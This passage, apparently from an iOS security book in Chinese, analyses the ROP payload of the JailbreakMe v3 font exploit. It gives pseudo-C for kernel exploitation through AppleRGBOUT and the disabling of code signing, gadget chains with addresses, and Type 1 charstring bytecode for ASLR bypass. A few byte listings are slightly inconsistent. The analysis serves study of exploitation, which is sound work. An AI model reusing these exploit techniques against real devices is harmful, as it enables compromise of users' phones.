

其中一些对于理解ROP有效载荷的工作原理特别有用。

你可以在 http://esec-lab.sogeti.com/post/Analysis-of-the-jailbreakme-v3-font-exploit 处找到关于该漏洞利用的详细解释。这里我们关注与主题相关的组件。负责将有效载荷写入内存的两个例程是例程8和例程9，具体取决于iPhone型号。使用了若干辅助例程：

- 例程4、5和7将值压入栈，同时考虑ASLR滑动。
- 例程6将一个dword与利用阶段获得的栈偏移相加后压入栈。
- 例程20和21对压入栈的值进行加法或减法运算。
- 例程24将压入栈的值保存到攻击者控制的位置。
- 例程25将存储在攻击者控制位置的地址压入栈。

有了这些信息，现在可以解释shellcode的作用了。用户态中的ROP有效载荷大致执行以下伪C操作：

```
mach_port_t self = mach_task_self();
lock(addr, 0x40);
match = IOServiceMatching("AppleRGBOUT");
IOKitWaitQuiet(0, 0);
amatch = IOServiceGetMatchingService(0, match);
IOServiceOpen(amatch, self, 0, &connect);
IOConnectCallsScalarMethod(connect, 21, callback, 2, 0, 0);
IOConnectCallsStructMethod(connect, 5, kpayload, 0x8b, 0, 0);
IOServiceClose(connect);
munlock(addr, 0x40);
void *locutsupr = malloc(0x8590);
zlib_uncompress(locutsupr, 0x8590, locutussource, 0x30eb);
fd = open("/tmp/locutus", O_WRONLY | O_CREAT | O_TRUNC, 0755);
write(fd, locutsupr, 0x8590);
close(fd);
posix_spawn(0, "/tmp/locutus", 0, 0, NULL, NULL);
// this will resume the execution r0 = 1337;
sp = crafted_offset;
```

这段代码首先做的是在特定地址映射一个ROP内核态shellcode（kpayload）。随后，它定位AppleRGBOUT IOKit服务，并使用两个IOConnectCall函数在模块中触发漏洞。此时，内核shellcode被执行。这个shellcode同样是ROP，它会禁用若干保护措施，包括代码签名，以便当执行返回到用户态时，locutus应用程序可以运行。事实上，shellcode随后继续通过取消映射shellcode、解压缩locutus二进制文件、将其写入文件并启动它。

最后，为了避免崩溃MobileSafari，通过仔细将栈指针设置到安全位置，并将r0设置为表示易受攻击函数返回值的值来恢复执行。

分析整个ROP有效载荷由于其大小和复杂性需要占用整整一章。因此，我们只关注其中的一些特定小工具和重复模式。

首先，整个有效载荷是使用包装必要小工具的Python代码编写的。因此，生成的shellcode中包含大量重复指令。毫无疑问，最常用且最有趣的一个是用于调用函数的小工具。以下小工具对应于这个C函数调用，它在有效载荷中用于调试目的非常频繁：

```
char *str;
fprintf(stderr, "Result for %s was 0x%x\n", str);
// /r7 starts with a pop{r4, r7, pc}
0x1e9c // /r4, this is an address that will be adjusted with the infoleak
0x0 // /r7
0x3002b379 // /pc, this does: ldr r0, [r0, #0] pop{r7, pc}
0x0 // /r7
0x32882613 // /pc, this does: str r0, [r4, #0] pop{r4, pc}
0x1e4c // /r4, this address will be adjusted with the infoleak
0x32882613 // /pc, this does: str r0, [r4, #0] pop{r4, pc}
0x32c292fd // /r4, address of fprintf
0x10f57538 // /pc, this does: pop {r0, r1, r2, r3, pc}
0x3e810084 // /r0, address of __stderrp
0x1eeec8 // /r1, address adjusted with the infoleak
0x1eee08 // /r2, address adjusted with the infoleak
0x0 // /r3
0x3002b379 // /pc, this does: ldr r0, [r0, #0] pop{r7, pc}
0x1ed4d8 // /r7, adjusted with the infoleak
0x3001a899 // /pc, this does: blx r4 sub sp, r7, #4 pop{r4, r7, pc}
0x332a6129 // /r4, address of mach_task_self
0x1e4c // /r7, adjusted with the infoleak
0x3001a849 // /pc, this does: blx r4 sub sp, r7, #4 pop{r4, r7, pc}
```

就大部分而言，剩余的代码并不太复杂，它大量使用之前演示的模式来执行函数调用。shellcode的另外两个相关部分是开头和结尾，分别计算ASLR差值和恢复执行。

负责写入有效载荷的T1例程在开头执行以下指令：

```
0x00000000 8c push 0x1
0x00000001 8c push 0x1
0x00000002 a4 push 0x19
0x00000003 0c 10 callothersub #25 nargs=1;
get_buildchar top[0] = decoder->buildchar[idx];
```

这个序列只是按逆序压入例程号、0x19、参数个数0x1以及要传递给函数的参数。该函数将利用泄露的C函数T1_Parse_Glyph的地址压入栈。随后，执行以下代码：

```
0x00000005 ff 33 73 f6 41 push 0x3373f641
0x0000000c 8d push 0x2
0x0000000d a0 push 0x15
0x0000000e 0c 10 callothersub #21 nargs=2;
substr top[0] -= top[1]; top++
```

例程21获取压入栈的两个值（在内存中找到的T1_Parse_Glyph函数地址和库中同一函数的原始地址），并将两者的差值压入栈，该差值将通过以下代码稍后存储在攻击者控制的位置：

```
0x00000010 8c push 0x1
0x00000011 8d push 0x2
0x00000012 a3 push 0x18
0x00000013 0c 10 callothersub #24 nargs=2;
set_buildchar decoder->buildchar[idx] = top[0];
```

这个现在包含ASLR差值的位置被例程4、5和7用来正确重定位有效载荷的其余部分。下一步是计算一个特定小工具的地址，该小工具用于递增栈指针。这是通过以下代码完成的：

```
0x00000015 8b push 0x0
0x00000016 ff 32 87 9f 4b push 0x32879f4b
0x0000001d 8c push 0x1
0x0000001e 8c push 0x1
0x0000001f a4 push 0x19
0x00000020 0c 10 callothersub #25 nargs=1;
get_buildchar top[0] = decoder->buildchar[idx];
0x00000022 8d push 0x2
0x00000023 9f push 0x14
0x00000024 0c 10 callothersub #20 nargs=2;
add top[0] += top[1]; top++
0x00000026 0c 21 op_setcurrentpoint ; top -= 2; x=top[0];
y=top[1]; decoder->flex_state=0
```

存储在内存中的小工具是首先执行的，并执行以下操作：

```
add sp, #320
pop {r4, r5, pc}
```

下一段代码将三个dword压入栈，这些dword是前一个小工具工作所必需的：

```
0x00000028 8b push 0x0
0x00000029 8f push 0x4
0x0000002a 0a callsubr #04 ; subr_put_dword
0x0000002b 8b push 0x0
0x0000002c 8f push 0x4
0x0000002d 0a callsubr #04 ; subr_put_dword
0x0000002e 30 00 5c bd push 0x3005cbd
0x00000032 ff 00 05 00 00 push 0x5
0x00000033 ff 00 05 00 00 push 0x5
0x00000038 0a callsubr #05 ; subr_put_dword_adjust_lib
```

这段代码实际上将以下dword压入栈：

- 0x0
- 0x0
- 0x3005cbd + ASLR偏移量

从那里开始，栈指针再次被调整，并执行ROP有效载荷的其余部分。有效载荷的最后一部分将寄存器R0设置为1337，然后将栈指针设置到允许攻击者恢复执行的位置：

```
0x00000aff ff 10 00 05 39 push 0x10000539
0x00000b04 ff 10 00 00 00 push 0x10000000
0x00000b09 ff 00 02 00 00 push 0x2
0x00000b0e ff 15 00 00 push 0x15
0x00000b13 0c 10 callothersub #21 nargs=2;
subtract [top-0] = top[1]; top++
```

由于某些值无法压入应用程序栈，因此使用了一个技巧。这个技巧包括减去两个合法值，以便在栈上留下所需的值。在前面的代码中，0x10000539和0x10000000作为参数传递给函数21。减法结果被压入栈，即1337。然后有效载荷通过位于0x3005e97的小工具将1337存储到R0中：

```
0x00000b17 8b push 0x0
0x00000b18 8f push 0x4
0x00000b19 0a callsubr #04 ; subr_put_dword
0x00000b1a ff 30 00 5e 97 push 0x3005e97
0x00000b1f ff 00 05 00 00 push 0x5
0x00000b24 0a callsubr #05 ; subr_put_dword_adjust_lib
```

此时，有效载荷中缺少的唯一部分是将栈指针设置到不会导致浏览器崩溃的安全位置：

```
0x00000b25 8b push 0x0
0x00000b26 8f push 0x4
0x00000b27 0a callsubr #04 ; subr_put_dword
```

